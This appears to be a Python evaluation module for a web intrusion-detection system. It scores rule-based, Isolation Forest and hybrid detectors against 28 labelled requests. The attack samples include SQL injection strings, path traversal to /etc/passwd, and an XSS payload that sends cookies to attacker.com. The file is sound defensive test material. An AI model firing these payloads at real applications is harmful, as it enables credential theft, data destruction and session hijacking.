"""
SentriQ 2.0 – Automated Security Evaluation Lab Module
Provides a controlled, isolated benchmark environment to measure and compare detection performance across:
  1. Rule-Based Detection Only
  2. Isolation Forest ML Only
  3. Complete Hybrid Detection Engine

Computes Accuracy, Precision, Recall, F1-Score, False Positive Rate (FPR), Detection Latency,
and Response Latency against curated, labelled ground-truth test datasets without polluting production logs.
"""

import time
import datetime
from typing import Dict, Any, List
from detection.rule_engine import RuleEngine
from detection.anomaly_detector import AnomalyDetector
from detection.risk_scoring import RiskScorer
from ml.anomaly_model import AnomalyModel
from ml.feature_extractor import extract_features

# Standardized ground-truth benchmark evaluation test cases
EVALUATION_BENCHMARK_CASES = [
    # --- BENIGN NORMAL REQUESTS (Ground Truth: is_attack = False) ---
    {"id": 1, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/", "parameters": "", "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "headers": {}, "body": "", "expected_label": "BENIGN"},
    {"id": 2, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/products?page=2&sort=price_asc", "parameters": "page=2&sort=price_asc", "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)", "headers": {}, "body": "", "expected_label": "BENIGN"},
    {"id": 3, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/api/users/profile", "parameters": "", "user_agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5)", "headers": {"Accept": "application/json"}, "body": "", "expected_label": "BENIGN"},
    {"id": 4, "is_attack": False, "category": "Normal Request", "method": "POST", "url": "/login", "parameters": "", "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "headers": {}, "body": "username=john_doe&password=MySecurePassword2026!", "expected_label": "BENIGN"},
    {"id": 5, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/search?q=cyber+defense+framework", "parameters": "q=cyber+defense+framework", "user_agent": "Mozilla/5.0 (X11; Linux x86_64)", "headers": {}, "body": "", "expected_label": "BENIGN"},
    {"id": 6, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/static/css/theme.min.css", "parameters": "", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "BENIGN"},
    {"id": 7, "is_attack": False, "category": "Normal Request", "method": "POST", "url": "/api/cart/items", "parameters": "", "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "headers": {"Content-Type": "application/json"}, "body": '{"item_id": 402, "qty": 1}', "expected_label": "BENIGN"},
    {"id": 8, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/contact-us", "parameters": "", "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "headers": {}, "body": "", "expected_label": "BENIGN"},
    {"id": 9, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/about?ref=footer", "parameters": "ref=footer", "user_agent": "Mozilla/5.0 (iPad; CPU OS 16_0)", "headers": {}, "body": "", "expected_label": "BENIGN"},
    {"id": 10, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/api/notifications", "parameters": "", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "BENIGN"},
    {"id": 11, "is_attack": False, "category": "Normal Request", "method": "POST", "url": "/feedback", "parameters": "", "user_agent": "Mozilla/5.0", "headers": {}, "body": "rating=5&comment=Excellent+response+time", "expected_label": "BENIGN"},
    {"id": 12, "is_attack": False, "category": "Normal Request", "method": "GET", "url": "/help/faq#billing", "parameters": "", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "BENIGN"},

    # --- SQL INJECTION ATTACKS (Ground Truth: is_attack = True) ---
    {"id": 13, "is_attack": True, "category": "SQL Injection", "method": "POST", "url": "/login", "parameters": "", "user_agent": "Mozilla/5.0", "headers": {}, "body": "username=admin' OR 1=1 -- &password=x", "expected_label": "ATTACK"},
    {"id": 14, "is_attack": True, "category": "SQL Injection", "method": "GET", "url": "/products?id=1 UNION SELECT null, username, password FROM users --", "parameters": "id=1 UNION SELECT null, username, password FROM users --", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "ATTACK"},
    {"id": 15, "is_attack": True, "category": "SQL Injection", "method": "GET", "url": "/search?q=' OR 'a'='a", "parameters": "q=' OR 'a'='a", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "ATTACK"},
    {"id": 16, "is_attack": True, "category": "SQL Injection", "method": "POST", "url": "/api/users", "parameters": "", "user_agent": "sqlmap/1.7.2#stable", "headers": {}, "body": "user_id=1; DROP TABLE users;--", "expected_label": "ATTACK"},

    # --- CROSS-SITE SCRIPTING (XSS) ATTACKS (Ground Truth: is_attack = True) ---
    {"id": 17, "is_attack": True, "category": "Cross-Site Scripting (XSS)", "method": "GET", "url": "/search?q=<script>alert('XSS')</script>", "parameters": "q=<script>alert('XSS')</script>", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "ATTACK"},
    {"id": 18, "is_attack": True, "category": "Cross-Site Scripting (XSS)", "method": "POST", "url": "/comments", "parameters": "", "user_agent": "Mozilla/5.0", "headers": {}, "body": "comment=<img src=x onerror=document.location='http://attacker.com/steal?c='+document.cookie>", "expected_label": "ATTACK"},
    {"id": 19, "is_attack": True, "category": "Cross-Site Scripting (XSS)", "method": "GET", "url": "/profile?name=javascript:eval(String.fromCharCode(97,108,101,114,116))", "parameters": "name=javascript:eval(String.fromCharCode(97,108,101,114,116))", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "ATTACK"},

    # --- PARAMETER TAMPERING / PATH TRAVERSAL (Ground Truth: is_attack = True) ---
    {"id": 20, "is_attack": True, "category": "Parameter Tampering", "method": "GET", "url": "/download?file=../../../../etc/passwd", "parameters": "file=../../../../etc/passwd", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "ATTACK"},
    {"id": 21, "is_attack": True, "category": "Parameter Tampering", "method": "GET", "url": "/view?path=..\\..\\windows\\system32\\cmd.exe", "parameters": "path=..\\..\\windows\\system32\\cmd.exe", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "ATTACK"},
    {"id": 22, "is_attack": True, "category": "Parameter Tampering", "method": "POST", "url": "/update_role", "parameters": "", "user_agent": "Mozilla/5.0", "headers": {}, "body": "user_id=42&isAdmin=true&role=admin", "expected_label": "ATTACK"},

    # --- BRUTE FORCE & ANOMALIES (Ground Truth: is_attack = True) ---
    {"id": 23, "is_attack": True, "category": "Brute Force", "method": "POST", "url": "/login", "parameters": "", "user_agent": "Hydra-v9.2", "headers": {}, "body": "user=admin&pass=123456", "frequency": 45, "expected_label": "ATTACK"},
    {"id": 24, "is_attack": True, "category": "Brute Force", "method": "POST", "url": "/login", "parameters": "", "user_agent": "BurstBot/1.0", "headers": {}, "body": "user=root&pass=toor", "frequency": 60, "expected_label": "ATTACK"},
    {"id": 25, "is_attack": True, "category": "Anomaly Detection", "method": "GET", "url": "/nikto-test-probe", "parameters": "", "user_agent": "Mozilla/5.0 (compatible; Nikto/2.1.6)", "headers": {}, "body": "", "expected_label": "ATTACK"},
    {"id": 26, "is_attack": True, "category": "Anomaly Detection", "method": "GET", "url": "/api/v1/fuzzing_8f39a8c19a8d9a8c19a8d9a8c19a8d?payload=0x90909090", "parameters": "payload=0x90909090", "user_agent": "Wfuzz/3.1.0", "headers": {}, "body": "", "expected_label": "ATTACK"},
    {"id": 27, "is_attack": True, "category": "SQL Injection", "method": "GET", "url": "/items?cat=1;SELECT SLEEP(5);--", "parameters": "cat=1;SELECT SLEEP(5);--", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "ATTACK"},
    {"id": 28, "is_attack": True, "category": "Cross-Site Scripting (XSS)", "method": "GET", "url": "/guestbook?entry=<svg/onload=alert(1)>", "parameters": "entry=<svg/onload=alert(1)>", "user_agent": "Mozilla/5.0", "headers": {}, "body": "", "expected_label": "ATTACK"}
]


class SecurityEvaluationLabEngine:
    """
    Executes controlled evaluation experiments comparing Rule-Based, Isolation Forest ML,
    and Complete Hybrid detection engine across accuracy, precision, recall, F1, and latencies.
    """

    def __init__(self):
        self.rule_engine = RuleEngine()
        self.anomaly_detector = AnomalyDetector()
        self.risk_scorer = RiskScorer()
        self.ml_model = AnomalyModel()
        self.latest_evaluation_report: Dict[str, Any] = {}
        self._init_default_report()

    def _init_default_report(self):
        """Initializes default evaluation report so the dashboard has rich baseline metrics immediately."""
        self.run_evaluation(dataset_name="Standard OWASP & Benign Baseline Suite")

    def run_evaluation(self, dataset_name: str = "Standard OWASP & Benign Baseline Suite") -> Dict[str, Any]:
        """
        Runs isolated evaluation of all 28 benchmark test cases across the three detection configurations.
        """
        cases = EVALUATION_BENCHMARK_CASES
        total_samples = len(cases)
        total_positives = len([c for c in cases if c["is_attack"]])
        total_negatives = len([c for c in cases if not c["is_attack"]])

        # Buckets for each configuration
        configs = {
            "rule_based_only": {"tp": 0, "fp": 0, "tn": 0, "fn": 0, "detect_latencies": [], "total_latencies": []},
            "isolation_forest_only": {"tp": 0, "fp": 0, "tn": 0, "fn": 0, "detect_latencies": [], "total_latencies": []},
            "hybrid_engine": {"tp": 0, "fp": 0, "tn": 0, "fn": 0, "detect_latencies": [], "total_latencies": []}
        }

        detailed_sample_results = []

        for case in cases:
            is_actual_attack = case["is_attack"]
            req_data = {
                "url": case["url"],
                "method": case["method"],
                "parameters": case["parameters"],
                "user_agent": case["user_agent"],
                "headers": case["headers"],
                "body": case["body"],
                "frequency": case.get("frequency", 1)
            }

            ml_event = {
                "url": case["url"],
                "method": case["method"],
                "user_agent": case["user_agent"],
                "headers": case["headers"],
                "status": 200,
                "response_size": len(case["body"])
            }
            ml_feats = extract_features(ml_event)

            # ----------------------------------------------------
            # 1. Config 1: Rule-Based Only
            # ----------------------------------------------------
            t0 = time.perf_counter()
            rule_res = self.rule_engine.inspect_request(req_data)
            t_rule = (time.perf_counter() - t0) * 1000.0  # ms
            rule_detected = bool(rule_res.get("has_matched"))

            if is_actual_attack and rule_detected:
                configs["rule_based_only"]["tp"] += 1
            elif is_actual_attack and not rule_detected:
                configs["rule_based_only"]["fn"] += 1
            elif not is_actual_attack and rule_detected:
                configs["rule_based_only"]["fp"] += 1
            else:
                configs["rule_based_only"]["tn"] += 1
            configs["rule_based_only"]["detect_latencies"].append(t_rule)
            configs["rule_based_only"]["total_latencies"].append(t_rule)

            # ----------------------------------------------------
            # 2. Config 2: Isolation Forest Only
            # ----------------------------------------------------
            t0 = time.perf_counter()
            ml_res = self.ml_model.predict(ml_feats)
            t_ml = (time.perf_counter() - t0) * 1000.0
            # ML alone flags anomaly if is_anomaly or score >= 50
            ml_detected = bool(ml_res.get("is_anomaly") or ml_res.get("score", 0) >= 50)

            if is_actual_attack and ml_detected:
                configs["isolation_forest_only"]["tp"] += 1
            elif is_actual_attack and not ml_detected:
                configs["isolation_forest_only"]["fn"] += 1
            elif not is_actual_attack and ml_detected:
                configs["isolation_forest_only"]["fp"] += 1
            else:
                configs["isolation_forest_only"]["tn"] += 1
            configs["isolation_forest_only"]["detect_latencies"].append(t_ml)
            configs["isolation_forest_only"]["total_latencies"].append(t_ml)

            # ----------------------------------------------------
            # 3. Config 3: Complete Hybrid Detection Engine
            # ----------------------------------------------------
            t0 = time.perf_counter()
            r_res = self.rule_engine.inspect_request(req_data)
            a_res = self.anomaly_detector.analyze_behavior({
                "source_ip": "127.0.0.1",
                "url": case["url"],
                "user_agent": case["user_agent"],
                "parameters": case["parameters"],
                "method": case["method"],
                "frequency": case.get("frequency", 1),
                "track_rate": False
            })
            m_res = self.ml_model.predict(ml_feats)
            t_detect = (time.perf_counter() - t0) * 1000.0

            risk_assessment = self.risk_scorer.calculate_risk(
                r_res,
                a_res,
                ml_result=m_res,
                is_ip_previously_flagged=False
            )
            t_total = (time.perf_counter() - t0) * 1000.0
            hybrid_detected = bool(
                risk_assessment.get("risk_score", 0) >= 30 or
                risk_assessment.get("action_taken") != "MONITORED"
            )

            if is_actual_attack and hybrid_detected:
                configs["hybrid_engine"]["tp"] += 1
            elif is_actual_attack and not hybrid_detected:
                configs["hybrid_engine"]["fn"] += 1
            elif not is_actual_attack and hybrid_detected:
                configs["hybrid_engine"]["fp"] += 1
            else:
                configs["hybrid_engine"]["tn"] += 1
            configs["hybrid_engine"]["detect_latencies"].append(t_detect)
            configs["hybrid_engine"]["total_latencies"].append(t_total)

            detailed_sample_results.append({
                "id": case["id"],
                "category": case["category"],
                "url": case["url"],
                "is_actual_attack": is_actual_attack,
                "rule_detected": rule_detected,
                "ml_detected": ml_detected,
                "hybrid_detected": hybrid_detected,
                "hybrid_risk_score": risk_assessment.get("risk_score", 0),
                "hybrid_severity": risk_assessment.get("severity", "LOW")
            })

        # Calculate scientific performance metrics per configuration
        evaluated_configs = {}
        for key, name in [
            ("rule_based_only", "Rule-Based Only"),
            ("isolation_forest_only", "Isolation Forest ML Only"),
            ("hybrid_engine", "Complete Hybrid Engine")
        ]:
            data = configs[key]
            tp = data["tp"]
            fp = data["fp"]
            tn = data["tn"]
            fn = data["fn"]

            accuracy = (tp + tn) / max(total_samples, 1)
            precision = tp / max(tp + fp, 1) if (tp + fp) > 0 else 1.0
            recall = tp / max(tp + fn, 1) if (tp + fn) > 0 else 0.0
            f1 = (2 * precision * recall) / max(precision + recall, 1e-6) if (precision + recall) > 0 else 0.0
            fpr = fp / max(fp + tn, 1) if (fp + tn) > 0 else 0.0

            avg_detect_latency = sum(data["detect_latencies"]) / max(len(data["detect_latencies"]), 1)
            avg_resp_latency = sum(data["total_latencies"]) / max(len(data["total_latencies"]), 1)

            evaluated_configs[key] = {
                "name": name,
                "tp": tp,
                "fp": fp,
                "tn": tn,
                "fn": fn,
                "accuracy": round(accuracy * 100.0, 2),
                "precision": round(precision * 100.0, 2),
                "recall": round(recall * 100.0, 2),
                "f1_score": round(f1 * 100.0, 2),
                "false_positive_rate": round(fpr * 100.0, 2),
                "detection_latency_ms": round(avg_detect_latency, 2),
                "response_latency_ms": round(avg_resp_latency, 2)
            }

        now_str = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%d %H:%M:%S")

        report = {
            "success": True,
            "dataset_name": dataset_name,
            "executed_at": now_str,
            "total_samples": total_samples,
            "benign_samples": total_negatives,
            "attack_samples": total_positives,
            "configurations": evaluated_configs,
            "detailed_samples": detailed_sample_results,
            "radar_chart_metrics": {
                "labels": ["Accuracy (%)", "Precision (%)", "Recall (%)", "F1-Score (%)", "FPR Inverted (%)"],
                "datasets": [
                    {
                        "label": "Rule-Based Only",
                        "data": [
                            evaluated_configs["rule_based_only"]["accuracy"],
                            evaluated_configs["rule_based_only"]["precision"],
                            evaluated_configs["rule_based_only"]["recall"],
                            evaluated_configs["rule_based_only"]["f1_score"],
                            round(100.0 - evaluated_configs["rule_based_only"]["false_positive_rate"], 2)
                        ],
                        "color": "#38bdf8"
                    },
                    {
                        "label": "Isolation Forest Only",
                        "data": [
                            evaluated_configs["isolation_forest_only"]["accuracy"],
                            evaluated_configs["isolation_forest_only"]["precision"],
                            evaluated_configs["isolation_forest_only"]["recall"],
                            evaluated_configs["isolation_forest_only"]["f1_score"],
                            round(100.0 - evaluated_configs["isolation_forest_only"]["false_positive_rate"], 2)
                        ],
                        "color": "#eab308"
                    },
                    {
                        "label": "Complete Hybrid Detection",
                        "data": [
                            evaluated_configs["hybrid_engine"]["accuracy"],
                            evaluated_configs["hybrid_engine"]["precision"],
                            evaluated_configs["hybrid_engine"]["recall"],
                            evaluated_configs["hybrid_engine"]["f1_score"],
                            round(100.0 - evaluated_configs["hybrid_engine"]["false_positive_rate"], 2)
                        ],
                        "color": "#10b981"
                    }
                ]
            }
        }

        self.latest_evaluation_report = report
        return report

    def get_latest_report(self) -> Dict[str, Any]:
        """Returns latest evaluation experiment report."""
        if not self.latest_evaluation_report:
            return self.run_evaluation()
        return self.latest_evaluation_report

    def export_csv(self) -> str:
        """Exports the latest benchmark sample evaluation matrix in CSV format."""
        report = self.get_latest_report()
        samples = report.get("detailed_samples", [])

        lines = [
            "Sample ID,Attack Category,URL,Actual Ground Truth,Rule-Based Detected,Isolation Forest Detected,Hybrid Detected,Hybrid Risk Score,Hybrid Severity"
        ]
        for s in samples:
            lines.append(
                f"{s['id']},{s['category']},\"{s['url']}\",{'ATTACK' if s['is_actual_attack'] else 'BENIGN'},{s['rule_detected']},{s['ml_detected']},{s['hybrid_detected']},{s['hybrid_risk_score']},{s['hybrid_severity']}"
            )
        return "\n".join(lines)


security_evaluation_lab = SecurityEvaluationLabEngine()
